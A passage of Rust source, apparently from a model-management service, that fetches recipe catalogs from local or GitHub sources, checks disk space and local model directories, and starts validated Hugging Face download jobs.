                modality: recipe_modality.clone(),
                config_sha256,
                draft_repos: draft_repos.clone(),
            });
        }
    }
    out
}

// ---- Fetching from local checkout or GitHub ----------------------------------------------------

fn find_recipes_roots(base: &Path) -> Vec<PathBuf> {
    [
        "hyperflare_recipes/recipes",
        "hyperflare_diffusion_recipes/recipes",
        "ignition/recipes",
        "recipes",
    ]
    .into_iter()
    .map(|rel| base.join(rel))
    .filter(|cand| cand.is_dir())
    .collect()
}

fn load_source_local(base: &Path) -> Result<Vec<RawRecipeEntry>, String> {
    let roots = find_recipes_roots(base);
    if roots.is_empty() {
        return Err(format!(
            "no recipes directory found under {}",
            base.display()
        ));
    }
    let mut entries = Vec::new();
    let mut seen: HashSet<(String, String)> = HashSet::new();
    for root in roots {
        let mut dirs: Vec<PathBuf> = fs::read_dir(&root)
            .map_err(|e| format!("cannot read {}: {e}", root.display()))?
            .flatten()
            .map(|e| e.path())
            .filter(|p| p.is_dir())
            .collect();
        dirs.sort();
        for dir in dirs {
            let mut files = BTreeMap::new();
            if let Ok(read) = fs::read_dir(&dir) {
                for item in read.flatten() {
                    let p = item.path();
                    if p.extension().and_then(|e| e.to_str()) == Some("py")
                        && let Some(fname) = p.file_name().and_then(|s| s.to_str())
                        && let Ok(text) = fs::read_to_string(&p)
                    {
                        files.insert(fname.to_owned(), text);
                    }
                }
            }
            for entry in parse_recipe_folder(&files) {
                if seen.insert((entry.recipe.clone(), entry.alias.clone())) {
                    entries.push(entry);
                }
            }
        }
    }
    Ok(entries)
}

const MAX_CATALOG_FETCH_BYTES: usize = 8 * 1024 * 1024;

fn optional_auth_token_for(url: &str) -> Option<String> {
    let token = if url.starts_with("https://huggingface.co/") {
        std::env::var("HF_TOKEN")
            .ok()
            .or_else(|| std::env::var("HUGGING_FACE_HUB_TOKEN").ok())
    } else if url.starts_with("https://api.github.com/")
        || url.starts_with("https://raw.githubusercontent.com/")
    {
        std::env::var("GITHUB_TOKEN")
            .ok()
            .or_else(|| std::env::var("GH_TOKEN").ok())
    } else {
        None
    };
    token
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty() && !s.contains('\r') && !s.contains('\n'))
        .map(str::to_owned)
}

async fn fetch_text(url: &str) -> Result<String, String> {
    let url = crate::http::ensure_http_url(url, "catalog URL")?;
    let mut req = crate::http::redirect_client()
        .get(url)
        .timeout(FETCH_TIMEOUT);
    if let Some(tok) = optional_auth_token_for(url)
        && let Ok(hv) = reqwest::header::HeaderValue::from_str(&format!("Bearer {tok}"))
    {
        req = req.header(reqwest::header::AUTHORIZATION, hv);
    }
    tokio::time::timeout(FETCH_TIMEOUT, async {
        let resp = req
            .send()
            .await
            .map_err(|e| crate::http::format_reqwest_error(url, e))?;
        let status = resp.status();
        if !status.is_success() {
            return Err(format!(
                "fetch failed (HTTP {}) for {}",
                status.as_u16(),
                crate::gateway::redact_secret_url(url)
            ));
        }
        crate::http::read_bounded_text(resp, url, MAX_CATALOG_FETCH_BYTES, true).await
    })
    .await
    .map_err(|_| {
        format!(
            "fetch timed out: {}",
            crate::gateway::redact_secret_url(url)
        )
    })?
}

async fn load_source_github(repo: &str, branch: &str) -> Result<Vec<RawRecipeEntry>, String> {
    let tree_url = format!("https://api.github.com/repos/{repo}/git/trees/{branch}?recursive=1");
    let tree_text = fetch_text(&tree_url).await?;
    let tree: Value =
        serde_json::from_str(&tree_text).map_err(|e| format!("invalid GitHub tree JSON: {e}"))?;
    let items = tree["tree"]
        .as_array()
        .ok_or_else(|| "GitHub tree missing `tree` array".to_owned())?;

    // Group relevant `.py` files per recipe folder (`recipe.py`, `checkpoint_schema.py`,
    // `config.py`, `draft_config.py`, `geometry.py`).
    let mut by_folder: BTreeMap<String, Vec<(String, String)>> = BTreeMap::new();
    for item in items {
        if item["type"].as_str() != Some("blob") {
            continue;
        }
        let Some(path) = item["path"].as_str() else {
            continue;
        };
        let rel = path
            .strip_prefix("hyperflare_recipes/recipes/")
            .or_else(|| path.strip_prefix("hyperflare_diffusion_recipes/recipes/"))
            .or_else(|| path.strip_prefix("ignition/recipes/"));
        let Some(rel) = rel else { continue };
        let Some((folder, file)) = rel.split_once('/') else {
            continue;
        };
        if file.contains('/') {
            continue;
        }
        if matches!(
            file,
            "recipe.py" | "checkpoint_schema.py" | "config.py" | "draft_config.py" | "geometry.py"
        ) {
            by_folder
                .entry(folder.to_owned())
                .or_default()
                .push((file.to_owned(), path.to_owned()));
        }
    }

    let sem = Arc::new(Semaphore::new(8));
    let mut handles = Vec::new();
    for (folder, file_list) in by_folder {
        if !file_list.iter().any(|(f, _)| f == "recipe.py") {
            continue;
        }
        for (fname, full_path) in file_list {
            let sem = sem.clone();
            let folder = folder.clone();
            let raw_url = format!("https://raw.githubusercontent.com/{repo}/{branch}/{full_path}");
            handles.push(tokio::spawn(async move {
                let _permit = sem.acquire_owned().await.ok();
                let content = fetch_text(&raw_url).await.ok();
                (folder, fname, content)
            }));
        }
    }

    let mut fetched: BTreeMap<String, BTreeMap<String, String>> = BTreeMap::new();
    for h in handles {
        if let Ok((folder, fname, Some(text))) = h.await {
            fetched.entry(folder).or_default().insert(fname, text);
        }
    }

    let mut entries = Vec::new();
    for files in fetched.values() {
        entries.extend(parse_recipe_folder(files));
    }
    Ok(entries)
}

async fn fetch_source(src: &RecipeSourceConfig) -> Result<Vec<RawRecipeEntry>, String> {
    if let Some(local) = &src.local_path {
        let path = local.clone();
        return tokio::task::spawn_blocking(move || load_source_local(&path))
            .await
            .map_err(|e| format!("local recipe task failed: {e}"))?;
    }
    let repo = src.repo.as_deref().ok_or_else(|| {
        format!(
            "recipe source '{}' has neither repo nor local_path",
            src.name
        )
    })?;
    load_source_github(repo, &src.branch).await
}

/// Diff fork recipes against baseline sources so forks surface new recipes (`fork_new`) and
/// changed revisions/repos (`fork_override`) without duplicating unchanged baseline entries.
fn diff_sources(sources: Vec<(String, Option<bool>, Vec<RawRecipeEntry>)>) -> Vec<DiffedEntry> {
    let mut out = Vec::new();
    let mut baseline: HashMap<(String, String), (String, String)> = HashMap::new();

    for (idx, (source_name, explicit_baseline, entries)) in sources.into_iter().enumerate() {
        let is_main = explicit_baseline
            .unwrap_or_else(|| idx == 0 || source_name.eq_ignore_ascii_case("main"));
        for entry in entries {
            let key = (entry.recipe.clone(), entry.alias.clone());
            if is_main {
                baseline.insert(key, (entry.repository.clone(), entry.revision.clone()));
                out.push(DiffedEntry {
                    entry,
                    source_name: source_name.clone(),
                    source_kind: "main",
                    overrides_repository: None,
                    overrides_revision: None,
                });
            } else if let Some((main_repo, main_rev)) = baseline.get(&key) {
                if main_repo == &entry.repository && main_rev == &entry.revision {
                    // Identical to main: omit duplicate.
                    continue;
                }
                out.push(DiffedEntry {
                    entry,
                    source_name: source_name.clone(),
                    source_kind: "fork_override",
                    overrides_repository: Some(main_repo.clone()),
                    overrides_revision: Some(main_rev.clone()),
                });
            } else {
                out.push(DiffedEntry {
                    entry,
                    source_name: source_name.clone(),
                    source_kind: "fork_new",
                    overrides_repository: None,
                    overrides_revision: None,
                });
            }
        }
    }
    out
}

// ---- Local `/mnt/models` inspection & disk stats -----------------------------------------------

pub fn statvfs_bytes(path: &Path) -> (Option<u64>, Option<u64>) {
    let mut probe = path;
    while !probe.exists() {
        let Some(parent) = probe.parent() else {
            return (None, None);
        };
        probe = parent;
    }
    let Ok(c_path) = CString::new(probe.as_os_str().as_bytes()) else {
        return (None, None);
    };
    let mut stat: libc::statvfs = unsafe { std::mem::zeroed() };
    // SAFETY: `c_path` is a valid NUL-terminated path and `stat` is writable.
    if unsafe { libc::statvfs(c_path.as_ptr(), &mut stat) } != 0 {
        return (None, None);
    }
    let frsize = stat.f_frsize;
    let total = stat.f_blocks.saturating_mul(frsize);
    let free = stat.f_bavail.saturating_mul(frsize);
    (Some(total), Some(free))
}

/// Detect whether `path` (or its nearest existing ancestor) resides on a network filesystem
/// (NFS, SMB/CIFS, CephFS, Lustre, 9P, AFS, or FUSE mounts such as sshfs/rclone).
pub fn is_network_fs(path: &Path) -> Option<bool> {
    let mut probe = path;
    while !probe.exists() {
        probe = probe.parent()?;
    }
    let c_path = CString::new(probe.as_os_str().as_bytes()).ok()?;
    let mut stat: libc::statfs = unsafe { std::mem::zeroed() };
    // SAFETY: `c_path` is a valid NUL-terminated path and `stat` is writable.
    if unsafe { libc::statfs(c_path.as_ptr(), &mut stat) } != 0 {
        return None;
    }
    let magic = stat.f_type as u64;
    // Linux filesystem magic constants from `<linux/magic.h>`.
    const NFS_SUPER_MAGIC: u64 = 0x6969;
    const SMB_SUPER_MAGIC: u64 = 0x517B;
    const CIFS_SUPER_MAGIC: u64 = 0xFF53_4D42;
    const SMB2_SUPER_MAGIC: u64 = 0xFE53_4D42;
    const FUSE_SUPER_MAGIC: u64 = 0x6573_5546;
    const CEPH_SUPER_MAGIC: u64 = 0x00C3_6400;
    const LUSTRE_SUPER_MAGIC: u64 = 0x0BD0_0BD0;
    const V9FS_MAGIC: u64 = 0x0102_1997;
    const AFS_SUPER_MAGIC: u64 = 0x5346_414F;
    Some(matches!(
        magic,
        NFS_SUPER_MAGIC
            | SMB_SUPER_MAGIC
            | CIFS_SUPER_MAGIC
            | SMB2_SUPER_MAGIC
            | FUSE_SUPER_MAGIC
            | CEPH_SUPER_MAGIC
            | LUSTRE_SUPER_MAGIC
            | V9FS_MAGIC
            | AFS_SUPER_MAGIC
    ))
}

/// Heuristic: returns true when a repository/revision looks like a prepared FLARE core rather
/// than a raw Ignition source checkpoint (e.g. `org/Model-FLARE` or `gb10-tp2` revision).
pub fn looks_like_flare_core_repo(repository: &str, revision: &str) -> bool {
    let repo_name = default_dir_name(repository).to_ascii_lowercase();
    repo_name.ends_with("-flare")
        || repo_name.ends_with("_flare")
        || classify_core_branch(revision).is_some()
}

const PREVIEW_MAX_DEPTH: usize = 8;
const PREVIEW_MAX_ENTRIES: usize = 16_384;
/// Generous safety depth cap for exact destructive-delete accounting: prevents stack/path
/// pathology on malformed trees (symlinks are already skipped) while covering every realistic
/// model or core directory tree.
const EXACT_MAX_DEPTH: usize = 64;
const PREVIEW_SAMPLE_LIMIT: usize = 8;

#[derive(Copy, Clone, Debug, PartialEq, Eq)]
enum DirWalkCap {
    /// Fast bounded walk for UI previews (`dry_run`) and catalog summaries.
    Preview,
    /// Unbounded-entry non-symlink walk (safety depth cap 64) for exact `freed_bytes`
    /// accounting on confirmed deletions and audit records.
    Exact,
}

#[derive(Default)]
struct DirWalkStats {
    bytes: u64,
    file_count: usize,
    sample_files: Vec<String>,
    truncated: bool,
}

fn scan_dir_stats(root: &Path, cap: DirWalkCap) -> DirWalkStats {
    let max_depth = match cap {
        DirWalkCap::Preview => PREVIEW_MAX_DEPTH,
        DirWalkCap::Exact => EXACT_MAX_DEPTH,
    };
    let max_entries = match cap {
        DirWalkCap::Preview => Some(PREVIEW_MAX_ENTRIES),
        DirWalkCap::Exact => None,
    };
    let mut stats = DirWalkStats::default();
    let mut visited = 0usize;
    let mut all_samples: Vec<String> = Vec::new();
    let mut stack: Vec<(PathBuf, String, usize)> = vec![(root.to_path_buf(), String::new(), 0)];

    while let Some((dir, prefix, depth)) = stack.pop() {
        let Ok(entries) = fs::read_dir(&dir) else {
            continue;
        };
        for entry in entries.flatten() {
            visited += 1;
            if let Some(limit) = max_entries
                && visited > limit
            {
                stats.truncated = true;
                break;
            }
            let path = entry.path();
            let Ok(meta) = fs::symlink_metadata(&path) else {
                continue;
            };
            if meta.file_type().is_symlink() {
                continue;
            }
            let Some(name) = path.file_name().and_then(|s| s.to_str()) else {
                continue;
            };
            let rel = if prefix.is_empty() {
                name.to_owned()
            } else {
                format!("{prefix}/{name}")
            };
            if meta.is_file() {
                stats.file_count += 1;
                stats.bytes = stats.bytes.saturating_add(meta.len());
                if cap == DirWalkCap::Preview && all_samples.len() < 64 {
                    all_samples.push(rel);
                }
            } else if meta.is_dir() {
                if depth >= max_depth {
                    stats.truncated = true;
                } else {
                    stack.push((path, rel, depth + 1));
                }
            }
        }
        if stats.truncated && max_entries.is_some() {
            break;
        }
    }
    if cap == DirWalkCap::Preview {
        all_samples.sort();
        all_samples.truncate(PREVIEW_SAMPLE_LIMIT);
        stats.sample_files = all_samples;
    }
    stats
}

fn file_sha256_hex(path: &Path) -> Option<String> {
    let bytes = fs::read(path).ok()?;
    let digest = Sha256::digest(&bytes);
    Some(digest.iter().map(|b| format!("{b:02x}")).collect())
}

fn default_dir_name(repository: &str) -> String {
    repository
        .trim_end_matches('/')
        .rsplit('/')
        .next()
        .unwrap_or("model")
        .to_owned()
}

fn read_sidecar(dir: &Path) -> Option<DownloadSidecar> {
    let text = fs::read_to_string(dir.join(SIDECAR_FILE)).ok()?;
    serde_json::from_str(&text).ok()
}

fn scan_local_dirs(models_dir: &Path) -> Vec<LocalModelDir> {
    let Ok(entries) = fs::read_dir(models_dir) else {
        return Vec::new();
    };
    let mut out = Vec::new();
    for entry in entries.flatten() {
        let path = entry.path();
        let Ok(meta) = fs::symlink_metadata(&path) else {
            continue;
        };
        if !meta.is_dir() || meta.file_type().is_symlink() {
            continue;
        }
        let Some(name) = path.file_name().and_then(|s| s.to_str()) else {
            continue;
        };
        if name.starts_with('.') {
            continue;
        }
        let sidecar = read_sidecar(&path);
        out.push(LocalModelDir {
            dir_name: name.to_owned(),
            bytes: scan_dir_stats(&path, DirWalkCap::Exact).bytes,
            path,
            repository: sidecar.as_ref().map(|s| s.repository.clone()),
            revision: sidecar.as_ref().map(|s| s.revision.clone()),
            source: sidecar.and_then(|s| s.source),
        });
    }
    out.sort_by(|a, b| a.dir_name.cmp(&b.dir_name));
    out
}

/// Quote via `shell_join` because `target` is joined with configured `models_dir`/`cores_dir` and
/// may contain spaces or shell metacharacters.
fn format_hf_command(repo: &str, rev: &str, target: &Path) -> String {
    crate::maint::shell_join(&[
        "hf".to_owned(),
        "download".to_owned(),
        repo.to_owned(),
        "--revision".to_owned(),
        rev.to_owned(),
        "--local-dir".to_owned(),
        target.display().to_string(),
    ])
}

fn materialize_catalog(cfg: &CatalogConfig, fetched: &CachedFetch) -> CatalogResponse {
    let (disk_total_bytes, disk_free_bytes) = statvfs_bytes(&cfg.models_dir);
    let local_dirs = scan_local_dirs(&cfg.models_dir);
    let local_by_name: HashMap<&str, &LocalModelDir> = local_dirs
        .iter()
        .map(|d| (d.dir_name.as_str(), d))
        .collect();

    let mut recipes = Vec::with_capacity(fetched.diffed.len());
    for diff in &fetched.diffed {
        let e = &diff.entry;
        let local_only = e.repository.starts_with('/') || e.revision == "local";
        let dir_name = default_dir_name(&e.repository);
        let target_dir = if local_only && e.repository.starts_with('/') {
            PathBuf::from(&e.repository)
        } else {
            cfg.models_dir.join(&dir_name)
        };
        let hf_command = if local_only {
            String::new()
        } else {
            format_hf_command(&e.repository, &e.revision, &target_dir)
        };

        let draft_checkpoints = e
            .draft_repos
            .iter()
            .map(|(name, repo, rev)| {
                let ddir = cfg.models_dir.join(default_dir_name(repo));
                DraftCheckpoint {
                    name: name.clone(),
                    repository: repo.clone(),
                    revision: rev.clone(),
                    hf_command: format_hf_command(repo, rev, &ddir),
                }
            })
            .collect();

        let (local_status, installed_revision, local_bytes) = if local_only {
            let exists = target_dir.is_dir();
            let safe_size = if exists {
                let in_managed_root = std::fs::canonicalize(&target_dir).ok().is_some_and(|ct| {
                    std::fs::canonicalize(&cfg.models_dir)
                        .ok()
                        .is_some_and(|mr| ct.starts_with(&mr))
                        || std::fs::canonicalize(cfg.effective_cores_dir())
                            .ok()
                            .is_some_and(|cr| ct.starts_with(&cr))
                });
                in_managed_root.then(|| scan_dir_stats(&target_dir, DirWalkCap::Exact).bytes)
            } else {
                None
            };
            (
                if exists { "up_to_date" } else { "local_only" },
                exists.then(|| "local".to_owned()),
                safe_size,
            )
        } else if let Some(local) = local_by_name.get(dir_name.as_str()) {
            let sidecar_rev = local.revision.clone();
            let config_match = e.config_sha256.as_deref().and_then(|expected| {
                let actual = file_sha256_hex(&local.path.join("config.json"))?;
                Some(actual.eq_ignore_ascii_case(expected))
            });
            let status = if sidecar_rev.as_deref() == Some(e.revision.as_str())
                || config_match == Some(true)
            {
                "up_to_date"
            } else if sidecar_rev.is_some() || config_match == Some(false) {
                "update_available"
            } else {
                "present_unverified"
            };
            (status, sidecar_rev, Some(local.bytes))
        } else {
            ("not_downloaded", None, None)
        };

        let export_command = format_diffusion_export_command(e);

        recipes.push(RecipeCatalogItem {
            recipe: e.recipe.clone(),
            alias: e.alias.clone(),
            served_model_name: e.served_model_name.clone(),
            repository: e.repository.clone(),
            revision: e.revision.clone(),
            architecture: e.architecture.clone(),
            context: e.context,
            stored_bytes: e.stored_bytes,
            device_bytes: e.device_bytes,
            tp_sizes: e.tp_sizes.clone(),
            has_engram: e.has_engram,
            modality: e.modality.clone(),
            export_command,
            source_kind: diff.source_kind,
            source_name: diff.source_name.clone(),
            overrides_repository: diff.overrides_repository.clone(),
            overrides_revision: diff.overrides_revision.clone(),
            local_only,
            dir_name,
            target_dir,
            hf_command,
            draft_checkpoints,
            local_status,
            installed_revision,
            local_bytes,
        });
    }

    CatalogResponse {
        models_dir: cfg.models_dir.clone(),
        disk_total_bytes,
        disk_free_bytes,
        is_network_fs: is_network_fs(&cfg.models_dir),
        fetched_at: fetched.fetched_at,
        sources: fetched.sources.clone(),
        recipes,
        local_dirs,
    }
}

/// Fetch (or reuse TTL-cached) parsed recipes without performing blocking local disk scans.
async fn fetch_or_cached_recipes(app: &App, force_refresh: bool) -> CachedFetch {
    let ttl = Duration::from_secs(app.config.catalog.cache_ttl_seconds.max(60));
    if !force_refresh {
        let guard = app.catalog.cache.lock().await;
        if let Some(cached) = guard.as_ref()
            && cached.at.elapsed() < ttl
        {
            return cached.clone();
        }
    }

    let mut source_statuses = Vec::new();
    let mut raw_by_source = Vec::new();
    for src in &app.config.catalog.recipes {
        match fetch_source(src).await {
            Ok(list) => {
                source_statuses.push(SourceStatus {
                    name: src.name.clone(),
                    repo: src.repo.clone(),
                    branch: src.branch.clone(),
                    local_path: src.local_path.clone(),
                    ok: true,
                    recipe_count: list.len(),
                    error: None,
                });
                raw_by_source.push((src.name.clone(), src.baseline, list));
            }
            Err(err) => {
                source_statuses.push(SourceStatus {
                    name: src.name.clone(),
                    repo: src.repo.clone(),
                    branch: src.branch.clone(),
                    local_path: src.local_path.clone(),
                    ok: false,
                    recipe_count: 0,
                    error: Some(err),
                });
            }
        }
    }

    let any_ok = source_statuses.is_empty() || source_statuses.iter().any(|s| s.ok);
    let fetched = CachedFetch {
        at: Instant::now(),
        fetched_at: now_millis(),
        sources: source_statuses,
        diffed: diff_sources(raw_by_source),
    };
    if any_ok {
        *app.catalog.cache.lock().await = Some(fetched.clone());
    }
    fetched
}

/// Build a lowercased `repository -> modality` lookup from the TTL-cached recipe catalog,
/// warming or refreshing the recipe cache when needed so Cores never race Recipes.
async fn recipe_modality_index(app: &App, force_refresh: bool) -> HashMap<String, String> {
    let fetched = fetch_or_cached_recipes(app, force_refresh).await;
    build_recipe_modality_index(&fetched.diffed)
}

fn build_recipe_modality_index(diffed: &[DiffedEntry]) -> HashMap<String, String> {
    let mut index = HashMap::new();
    for d in diffed {
        if let Some(ref modality) = d.entry.modality {
            index
                .entry(d.entry.repository.to_ascii_lowercase())
                .or_insert_with(|| modality.clone());
        }
    }
    index
}

/// Fetch (or reuse cached) Ignition recipes across all configured sources and join with local
/// `/mnt/models` state.
pub async fn get_recipe_catalog(app: &App, force_refresh: bool) -> CatalogResponse {
    let fetched = fetch_or_cached_recipes(app, force_refresh).await;
    let cfg = app.config.catalog.clone();
    tokio::task::spawn_blocking(move || materialize_catalog(&cfg, &fetched))
        .await
        .unwrap_or_else(|_| materialize_catalog(&app.config.catalog, cached_empty()))
}

fn cached_empty() -> &'static CachedFetch {
    static EMPTY: std::sync::OnceLock<CachedFetch> = std::sync::OnceLock::new();
    EMPTY.get_or_init(|| CachedFetch {
        at: Instant::now(),
        fetched_at: 0,
        sources: Vec::new(),
        diffed: Vec::new(),
    })
}

// ---- Download runner & safe model delete -------------------------------------------------------

fn is_valid_hf_repo(repo: &str) -> bool {
    let Some((owner, name)) = repo.split_once('/') else {
        return false;
    };
    if name.contains('/') || owner.is_empty() || name.is_empty() {
        return false;
    }
    let ok = |s: &str| {
        s != "."
            && s != ".."
            && !s.starts_with('-')
            && s.bytes()
                .all(|b| b.is_ascii_alphanumeric() || b"-_.".contains(&b))
    };
    ok(owner) && ok(name)
}

fn is_valid_revision(rev: &str) -> bool {
    !rev.is_empty()
        && rev.len() <= 128
        && !rev.starts_with('-')
        && rev
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b"-_./".contains(&b))
        && !rev.contains("..")
}

fn is_valid_dir_name(name: &str) -> bool {
    !name.is_empty()
        && name.len() <= 160
        && !name.starts_with('.')
        && !name.contains('/')
        && !name.contains('\\')
        && name != "."
        && name != ".."
        && name
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b"-_.".contains(&b))
}

impl CatalogState {
    /// Load any persisted download/staging job snapshot from `state_directory/download-job.json`.
    /// Any job that was `"running"` when Uplink exited is reconciled to `"failed"`
    /// (`"interrupted by Uplink restart before completion"`) and recorded in history.
    pub fn open(state_directory: &Path) -> Self {
        let persist_path = state_directory.join("download-job.json");
        let mut inner = DownloadInner::default();

        if let Ok(raw) = fs::read_to_string(&persist_path) {
            match serde_json::from_str::<PersistedDownloads>(&raw) {
                Ok(mut persisted) => {
                    let mut next_id = persisted.next_id;
                    if let Some(cur) = &persisted.current {
                        next_id = next_id.max(cur.id);
                    }
                    for h in &persisted.history {
                        next_id = next_id.max(h.id);
                    }
                    persisted.history.truncate(MAX_HISTORY);
                    let mut changed = false;
                    if let Some(cur) = persisted.current.as_mut()
                        && cur.state == DownloadState::Running
                    {
                        cur.state = DownloadState::Failed;
                        cur.finished_at = Some(now_millis());
                        cur.error =
                            Some("interrupted by Uplink restart before completion".to_owned());
                        if cur.log.len() >= MAX_DOWNLOAD_LOG_LINES {
                            cur.log.remove(0);
                        }
                        cur.log.push(
                            "[chaldea] interrupted: Uplink restarted before download completed"
                                .to_owned(),
                        );
                        persisted.history.insert(0, cur.clone());
                        persisted.history.truncate(MAX_HISTORY);
                        changed = true;
                    }
                    inner.next_id = next_id;
                    inner.current = persisted.current;
                    inner.history = persisted.history;
                    if changed {
                        let snap = PersistedDownloads {
                            next_id: inner.next_id,
                            current: inner.current.clone(),
                            history: inner.history.clone(),
                        };
                        if let Err(err) =
                            crate::config::write_atomic_json_0600(&persist_path, &snap)
                        {
                            tracing::warn!(
                                path = %persist_path.display(),
                                error = %err,
                                "failed to persist reconciled download-job.json"
                            );
                        }
                    }
                }
                Err(err) => {
                    tracing::warn!(
                        path = %persist_path.display(),
                        error = %err,
                        "could not parse persisted download-job.json"
                    );
                    if let Some(n) = crate::config::salvage_json_u64_field(&raw, "next_id") {
                        inner.next_id = inner.next_id.max(n);
                    }
                    if let Some(id) = crate::config::salvage_json_u64_field(&raw, "id") {
                        inner.next_id = inner.next_id.max(id);
                    }
                }
            }
        }

        Self {
            cache: tokio::sync::Mutex::new(None),
            core_cache: tokio::sync::Mutex::new(None),
            downloads: Mutex::new(inner),
            events: broadcast::channel(256).0,
            persist_path: Some(persist_path),
            persist_lock: Mutex::new(()),
        }
    }

    fn persist_latest(&self) {
        let Some(path) = &self.persist_path else {
            return;
        };
        let _io = self.persist_lock.lock().unwrap_or_else(|e| e.into_inner());
        let persisted = {
            let inner = self.downloads.lock().unwrap_or_else(|e| e.into_inner());
            PersistedDownloads {
                next_id: inner.next_id,
                current: inner.current.clone(),
                history: inner.history.clone(),
            }
        };
        if let Err(err) = crate::config::write_atomic_json_0600(path, &persisted) {
            tracing::warn!(path = %path.display(), error = %err, "failed to persist download-job.json");
        }
    }

    /// Reconcile any active download job as interrupted right before Uplink shuts down.
    pub fn mark_shutdown_interrupted(&self) {
        let updated = {
            let mut inner = self.downloads.lock().unwrap_or_else(|e| e.into_inner());
            let Some(job) = inner
                .current
                .as_mut()
                .filter(|j| j.state == DownloadState::Running)
            else {
                return;
            };
            job.state = DownloadState::Failed;
            job.finished_at = Some(now_millis());
            job.error = Some("interrupted by Uplink shutdown".to_owned());
            let done = job.clone();
            inner.history.insert(0, done);
            inner.history.truncate(MAX_HISTORY);
            inner.cancel_tx = None;
            inner.lease = None;
            true
        };
        if updated {
            self.persist_latest();
        }
    }

    pub fn download_snapshot(&self) -> (Option<DownloadJob>, Vec<DownloadJob>) {
        let inner = self.downloads.lock().unwrap_or_else(|e| e.into_inner());
        (inner.current.clone(), inner.history.clone())
    }

    pub fn subscribe_downloads(&self) -> broadcast::Receiver<DownloadEvent> {
        self.events.subscribe()
    }

    pub fn subscriber_count(&self) -> usize {
        self.events.receiver_count()
    }

    pub fn cancel_download(&self, key: &str) -> Result<DownloadJob, CatalogError> {
        let inner = self.downloads.lock().unwrap_or_else(|e| e.into_inner());
        let Some(job) = inner
            .current
            .as_ref()
            .filter(|j| j.state == DownloadState::Running)
        else {
            return Err(CatalogError::Conflict(
                "no download is currently running".into(),
            ));
        };
        let snap = job.clone();
        if let Some(tx) = &inner.cancel_tx {
            let _ = tx.send(Some(key.to_owned()));
        }
        Ok(snap)
    }

    fn push_download_line(&self, id: u64, line: String) {
        {
            let mut inner = self.downloads.lock().unwrap_or_else(|e| e.into_inner());
            if let Some(job) = inner.current.as_mut().filter(|j| j.id == id) {
                if job.log.len() >= MAX_DOWNLOAD_LOG_LINES {
                    job.log.remove(0);
                }
                job.log.push(line.clone());
            }
        }
        let _ = self.events.send(DownloadEvent::Line { job: id, line });
    }

    fn finish_download(
        &self,
        id: u64,
        state: DownloadState,
        error: Option<String>,
    ) -> Option<DownloadJob> {
        let snap = {
            let mut inner = self.downloads.lock().unwrap_or_else(|e| e.into_inner());
            let job = inner.current.as_mut().filter(|j| j.id == id)?;
            job.state = state;
            job.finished_at = Some(now_millis());
            job.error = error;
            let done = job.clone();
            inner.history.insert(0, done.clone());
            inner.history.truncate(MAX_HISTORY);
            inner.cancel_tx = None;
            inner.lease = None;
            done
        };
        self.persist_latest();
        let _ = self
            .events
            .send(DownloadEvent::State(Box::new(snap.clone())));
        Some(snap)
    }
}

async fn audit_catalog(app: &App, event: &str, detail: Value) {
    let line = json!({
        "at": now_millis(),
        "event": event,
        "detail": detail,
    });
    app.record_audit("downloads", line).await;
}

/// Start an allowlisted `hf download` or `flare download` job.
pub async fn start_download(
    app: &Arc<App>,
    key: &str,
    req: DownloadRequest,
) -> Result<DownloadJob, CatalogError> {
    if !is_valid_hf_repo(&req.repository) {
        return Err(CatalogError::BadRequest(format!(
            "invalid Hugging Face repository '{}' (expected owner/name)",
            req.repository
        )));
    }
    if !is_valid_revision(&req.revision) {
        return Err(CatalogError::BadRequest(format!(
            "invalid revision '{}'",
            req.revision
        )));
    }
    let mode = match req.mode.as_deref().unwrap_or("hf") {
        "hf" => DownloadMode::Hf,
        "flare" => DownloadMode::Flare,
        other => {
            return Err(CatalogError::BadRequest(format!(
                "invalid download mode '{other}' (expected 'hf' or 'flare')"
            )));
        }
    };
    if mode == DownloadMode::Flare && !req.nodes.is_empty() {
        return start_core_push(
            app,
            key,
            CorePushRequest {
                core: req.repository,
                nodes: req.nodes,
                revision: Some(req.revision),
                roce_topology: req.roce_topology,
                roce_proxy: req.roce_proxy,
                transfer_streams: req.transfer_streams,
            },
        )
        .await;
    }
    let (target_kind, base_dir): (DownloadTarget, PathBuf) = if mode == DownloadMode::Flare {
        (
            DownloadTarget::FlareCache,
            CatalogConfig::flare_core_cache_dir(),
        )
    } else {
        let resolved_target = match req.target.as_deref() {
            Some("models") => DownloadTarget::Models,
            Some("cores") => DownloadTarget::Cores,
            Some(other) => {
                return Err(CatalogError::BadRequest(format!(
                    "invalid download target '{other}' (expected 'models' or 'cores')"
                )));
            }
            None => {
                if looks_like_flare_core_repo(&req.repository, &req.revision) {
                    DownloadTarget::Cores
                } else {
                    DownloadTarget::Models
                }
            }
        };
        let dir = if resolved_target == DownloadTarget::Cores {
            app.config.catalog.effective_cores_dir()
        } else {
            app.config.catalog.models_dir.clone()
        };
        (resolved_target, dir)
    };
    let dir_name = req.dir_name.unwrap_or_else(|| {
        if target_kind == DownloadTarget::Cores || mode == DownloadMode::Flare {
            core_dir_name(&req.repository, &req.revision)
        } else {
            default_dir_name(&req.repository)
        }
    });
    if !is_valid_dir_name(&dir_name) {
        return Err(CatalogError::BadRequest(format!(
            "invalid target directory name '{dir_name}'"
        )));
    }

    if let Some(expected) = req.expected_bytes
        && !req.force
        && let (_, Some(free)) = statvfs_bytes(&base_dir)
        && free < expected
    {
        return Err(CatalogError::Conflict(format!(
            "insufficient free space in {}: need {:.1} GiB, only {:.1} GiB available (pass force=true to override)",
            base_dir.display(),
            expected as f64 / (1024.0 * 1024.0 * 1024.0),
            free as f64 / (1024.0 * 1024.0 * 1024.0),
        )));
    }

    let target_dir = if mode == DownloadMode::Flare {
        base_dir
    } else {
        base_dir.join(&dir_name)
    };
    let (cancel_tx, cancel_rx) = watch::channel(None);
    let job = {
        let mut inner = app
            .catalog
            .downloads
            .lock()
            .unwrap_or_else(|e| e.into_inner());
        if let Some(cur) = inner
            .current
            .as_ref()
            .filter(|j| j.state == DownloadState::Running)
        {
            return Err(CatalogError::Conflict(format!(
                "download job {} ({}) is already running",
                cur.id, cur.repository
            )));
        }
        let lease = app
            .fleet_lease
            .try_acquire("download", format!("download {}", req.repository))
            .map_err(|h| {
                CatalogError::Conflict(format!("fleet is busy: {} ({})", h.owner, h.reason))
            })?;
        inner.next_id += 1;
        let id = inner.next_id;
        let job = DownloadJob {
            id,
            state: DownloadState::Running,
            mode,
            target: target_kind,
